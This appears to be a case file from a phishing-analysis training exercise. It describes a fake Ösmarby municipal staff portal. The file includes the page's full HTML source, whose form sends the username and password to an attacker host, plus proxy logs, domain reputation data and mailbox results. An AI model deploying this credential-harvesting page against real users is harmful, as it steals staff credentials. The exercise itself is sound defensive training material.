import type { PhishCase } from "../types";

const PAGE = "http://203.0.113.55/osmarby/personal/login.php?u=e.sjoberg%40osmarby.se&ref=roster";
const ACTION = "http://formrelay-sync.xyz/collect.php?src=osm";
const RESET = "http://203.0.113.55/osmarby/personal/reset.php";
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36 Edg/159.0.0.0";
const PRIVACY = "http://203.0.113.55/osmarby/personal/privacy.html";

const CLEAN = [
  { engine: "Arclight", verdict: "clean" as const },
  { engine: "Vigilo", verdict: "clean" as const },
  { engine: "Northwatch", verdict: "clean" as const },
  { engine: "Kestrel", verdict: "clean" as const },
  { engine: "Bastion", verdict: "clean" as const },
];

export const case_: PhishCase = {
  id: "staff-portal-login",
  title: "Staff portal page",
  channel: "web",
  level: "beginner",
  org: { name: "Ösmarby kommun", sector: "Municipality", country: "Sweden", size: "about 5,500 staff", mailPlatform: "Exchange Server 2019 on premises behind a Postfix and rspamd gateway", domain: "osmarby.se" },
  brief:
    "e.sjoberg (Home Care Nurse) asked the ICT service desk at 09:22 whether the staff portal page linked in this morning's rota email is ours. The page she opened on WS-HC-033 was captured in the analysis browser. " +
    "Review it, decide what happened, mark what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: false,
    tabTitle: "Sign in | Ösmarby Staff Portal",
    favicon: "Ö",
    theme: { page: "#eef4f3", text: "#1f2937", font: "sans" },
    arrivedFrom:
      "Check Point gateway GW-OSM-01 log: URL Filtering blade, rule 'Staff web access', action Accept, category Uncategorized: e.sjoberg on WS-HC-033 (10.42.16.33) opened this page at 09:14, " +
      "referred from the municipal web mail (Outlook on the web). The gateway's rows for the host are under Proxy logs.",
    body: [
      { t: "logo", spot: "s2", brand: "Ösmarby", color: "#1d4e89", sub: "Staff Portal" },
      { t: "p", inl: [{ t: "spot", spot: "s14", text: "Sign in with your Ösmarby account", bold: true }] },
      { t: "banner", spot: "s3", tone: "info", text: "Your session has expired. Please sign in again to open the shared document." },
      { t: "h", inl: [{ t: "spot", spot: "s4", text: "Sign in" }] },
      { t: "p", inl: [{ t: "spot", spot: "s5", text: "December home-care rota (Norra district) was shared with you by the Scheduling Office." }] },
      {
        t: "form", spot: "s7", action: ACTION, submit: "Sign in", submitColor: "#1d4e89",
        fields: [
          { label: "Email address", type: "email", value: "e.sjoberg@osmarby.se", spot: "s8" },
          { label: "Password", type: "password", spot: "s9" },
        ],
      },
      { t: "p", inl: [{ t: "link", spot: "s10", text: "Forgot your password?", href: RESET }] },
      { t: "small", inl: [{ t: "spot", spot: "s11", text: "For help, contact the ICT Service Desk on ext. 4100." }] },
      { t: "hr" },
      { t: "small", inl: [
        { t: "spot", spot: "s12", text: "© 2025 Ösmarby kommun" },
        " ",
        { t: "link", spot: "s13", text: "Privacy", href: PRIVACY },
      ] },
    ],
    source: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in | Ösmarby Staff Portal</title>
<link rel="stylesheet" href="assets/portal.css">
<link rel="icon" href="assets/favicon.png">
</head>
<body>
<div class="card">
  <img src="assets/osmarby-logo.svg" alt="Ösmarby Staff Portal" class="logo">
  <p class="tenant">Sign in with your Ösmarby account</p>
  <div class="notice">Your session has expired. Please sign in again to open the shared document.</div>
  <h1>Sign in</h1>
  <p>December home-care rota (Norra district) was shared with you by the Scheduling Office.</p>
  <form method="POST" action="http://formrelay-sync.xyz/collect.php?src=osm" id="f">
    <label>Email address</label>
    <input type="email" name="login" value="e.sjoberg@osmarby.se">
    <label>Password</label>
    <input type="password" name="passwd" autocomplete="off">
    <input type="hidden" name="ua" id="ua">
    <input type="hidden" name="ref" value="roster">
    <button type="submit">Sign in</button>
  </form>
  <p><a href="reset.php">Forgot your password?</a></p>
  <p class="small">For help, contact the ICT Service Desk on ext. 4100.</p>
  <hr>
  <p class="small">&copy; 2025 Ösmarby kommun <a href="privacy.html">Privacy</a></p>
</div>
<script>
  document.getElementById('ua').value = navigator.userAgent;
</script>
</body>
</html>`,
  },
  tools: {
    people: [
      { user: "e.sjoberg", role: "Home care nurse (asked the ICT service desk)" },
      { user: "j.holmqvist", role: "Social services caseworker" },
      { user: "s.nyberg", role: "Planning officer" },
      { user: "k.ostlund", role: "Payroll administrator" },
    ],
    urls: [
      {
        url: PAGE,
        finalUrl: PAGE,
        finalTitle: "Sign in | Ösmarby Staff Portal",
        httpRequests: [
          { method: "GET", url: PAGE, status: 200, note: "text/html, 2.4 KB, Server: nginx/1.18.0 (Ubuntu), no TLS" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/portal.css", status: 200, note: "text/css, 4.0 KB" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/osmarby-logo.svg", status: 200, note: "image/svg+xml, 3.1 KB" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/favicon.png", status: 200, note: "image/png, 1.1 KB" },
        ],
        formAction: ACTION,
        screenshotNote: "A sign-in card with a dark blue Ösmarby logo and the words 'Staff Portal', served over plain HTTP from the IP address 203.0.113.55. The email box holds e.sjoberg@osmarby.se; the password box is empty. The address bar shows 'Not secure'.",
      },
      {
        url: ACTION,
        redirects: [
          { url: ACTION, status: 302 },
          { url: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", status: 200 },
        ],
        finalUrl: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0",
        finalTitle: "Sign In | Ösmarby Staff Portal",
        httpRequests: [
          { method: "POST", url: ACTION, status: 302, note: "Sandbox test values login=test@example.org, passwd=Test1234; Location: https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0" },
          { method: "GET", url: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", status: 200, note: "text/html, 19 KB; valid certificate for sts.osmarby.se" },
        ],
        screenshotNote:
          "After the POST the browser is redirected to the staff sign-in on sts.osmarby.se: the same dark blue logo, an empty username box and a password box. No message about the first form is shown.",
      },
      {
        url: RESET,
        finalUrl: RESET,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: RESET, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
      {
        url: PRIVACY,
        finalUrl: PRIVACY,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: PRIVACY, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
    ],
    domains: [
      {
        domain: "formrelay-sync.xyz",
        registered: "2026-12-03",
        registrar: "NameCheap, Inc.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["dns1.registrar-servers.com", "dns2.registrar-servers.com"],
        a: ["203.0.113.56"],
        asn: "AS64514 (Strovia Cloud SRL, RO)",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "Newly registered" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "Crawled: /collect.php accepts POST with the fields login and passwd; Referer on 6 other hosts" },
          { engine: "Bastion", verdict: "unrated" },
        ],
        categories: ["Newly registered domain"],
        firstSeen: "2026-12-04",
      },
      {
        domain: "osmarby.se",
        registered: "1998-11-02",
        a: ["198.51.100.252"],
        asn: "AS64813 (Lingvik Drift AB, SE)",
        registrar: "Loopia AB",
        registrant: "Ösmarby kommun",
        nameServers: ["ns1.osmarby.se", "ns2.osmarby.se"],
        mx: ["10 mx1.osmarby.se", "20 mx2.osmarby.se"],
        spf: "v=spf1 mx -all",
        dmarc: "v=DMARC1; p=quarantine; pct=100; rua=mailto:dmarc@osmarby.se",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Government"],
      },
      {
        domain: "orbimail.io",
        registered: "2011-04-19",
        registrar: "MarkMonitor Inc.",
        registrant: "Orbimail GmbH",
        nameServers: ["ns1.orbimail.io", "ns2.orbimail.io"],
        mx: ["10 mx1.orbimail.io", "10 mx2.orbimail.io"],
        spf: "v=spf1 include:_spf.orbimail.io -all",
        dmarc: "v=DMARC1; p=reject; rua=mailto:dmarc@orbimail.io",
        dkim: [{ selector: "pm2024", record: "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAvYyHRI85mqxomQWyBSvHT8rrw73yXbQu69JlaV1cj4wbIRmKMirYCKQlzctCa6e3VorlLE70NmjaLHNOayJ6YkxZGX5RLfFUNoxDoSIqSyBBTh44qvvSL9cbPlJP8c+/J/29lNhFYqphwnzSBhwYFOXtkmBvsXwORKyw9n4+YfcCIoofGAo1YeiknoUgFW1y99OfHAmCov3iTLtznTc5SlNC1K+O1JPEUw7AGVuHyIgDB53ZznE6AYpzWn5SAAElbUR/MmwLrKJod1lK+gIwRAu/GCHgEGNTvUE28bul+CxRtqKqUmwiUCV+tkhV8ZRCrcHFRXawwQkanMz8WDOhhwIDAQAB" }],
        a: ["198.51.100.212"],
        asn: "AS64610 (Orbimail GmbH, DE)",
        reputation: CLEAN,
        categories: ["Free webmail"],
        cert: {
          issuer: "Sectigo RSA Domain Validation Secure Server CA",
          subject: "CN=orbimail.io",
          san: ["orbimail.io", "www.orbimail.io", "mail.orbimail.io"],
          notBefore: "2026-09-15",
          notAfter: "2027-04-02",
          ctFirstSeen: "2026-09-15",
        },
      },
    ],
    ips: [
      {
        ip: "203.0.113.55",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        rdns: "vps55.strovia-cloud.net",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "Crawled 2026-12-07: sign-in pages under /<name>/personal/ for 6 different organisation names" },
          { engine: "Vigilo", verdict: "suspicious" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.56",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "A record of formrelay-sync.xyz since 2026-12-03" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
    proxyTz: "CET (UTC+1)",
    proxyLogs: [
      { spot: "e6", time: "2026-12-08 09:14:22", user: "e.sjoberg", host: "WS-HC-033", method: "GET", url: PAGE, status: 200, bytes: 2458, action: "allowed", userAgent: UA, category: "Uncategorized" },
      { spot: "e7", time: "2026-12-08 09:14:22", user: "e.sjoberg", host: "WS-HC-033", method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/portal.css", status: 200, bytes: 4096, referer: PAGE, action: "allowed", userAgent: UA, category: "Uncategorized" },
      { spot: "e8", time: "2026-12-08 09:15:07", user: "e.sjoberg", host: "WS-HC-033", method: "POST", url: ACTION, status: 302, bytes: 312, requestBytes: 61, location: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", referer: "http://203.0.113.55/", action: "allowed", userAgent: UA, category: "Uncategorized" },
      { spot: "e9", time: "2026-12-08 09:15:08", user: "e.sjoberg", host: "WS-HC-033", method: "GET", url: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", status: 200, bytes: 19412, referer: "http://203.0.113.55/", action: "allowed", userAgent: UA, category: "Business" },
    ],
    mailboxSearch: {
      tz: "CET (UTC+1)",
      rows: [
        { spot: "e1", time: "2026-12-08 09:02:41", recipient: "e.sjoberg@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796716961.Lw4Qe8Nd2Xc7@orbimail.io>" },
        { spot: "e2", time: "2026-12-08 09:02:43", recipient: "j.holmqvist@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796716963.Fz1Tb6Kp9Vr3@orbimail.io>" },
        { spot: "e4", time: "2026-12-08 09:02:44", recipient: "s.nyberg@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Junk", messageId: "<pm.1796716964.Hc8Ym2Ws5Ja0@orbimail.io>" },
        { spot: "e5", time: "2026-12-08 09:02:46", recipient: "k.ostlund@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796716966.Pd3Rn7Gv1Ue9@orbimail.io>" },
        { spot: "e3", time: "2026-12-07 15:30:12", recipient: "hemtjanst-norra@osmarby.se", sender: "schema@osmarby.se", subject: "Rota changes week 50", status: "Delivered", messageId: "<4c91d0e2a7b34f6e8d15b2c09a7e3f61@EXCH01.osmarby.local>" },
      ],
    },
  },
};
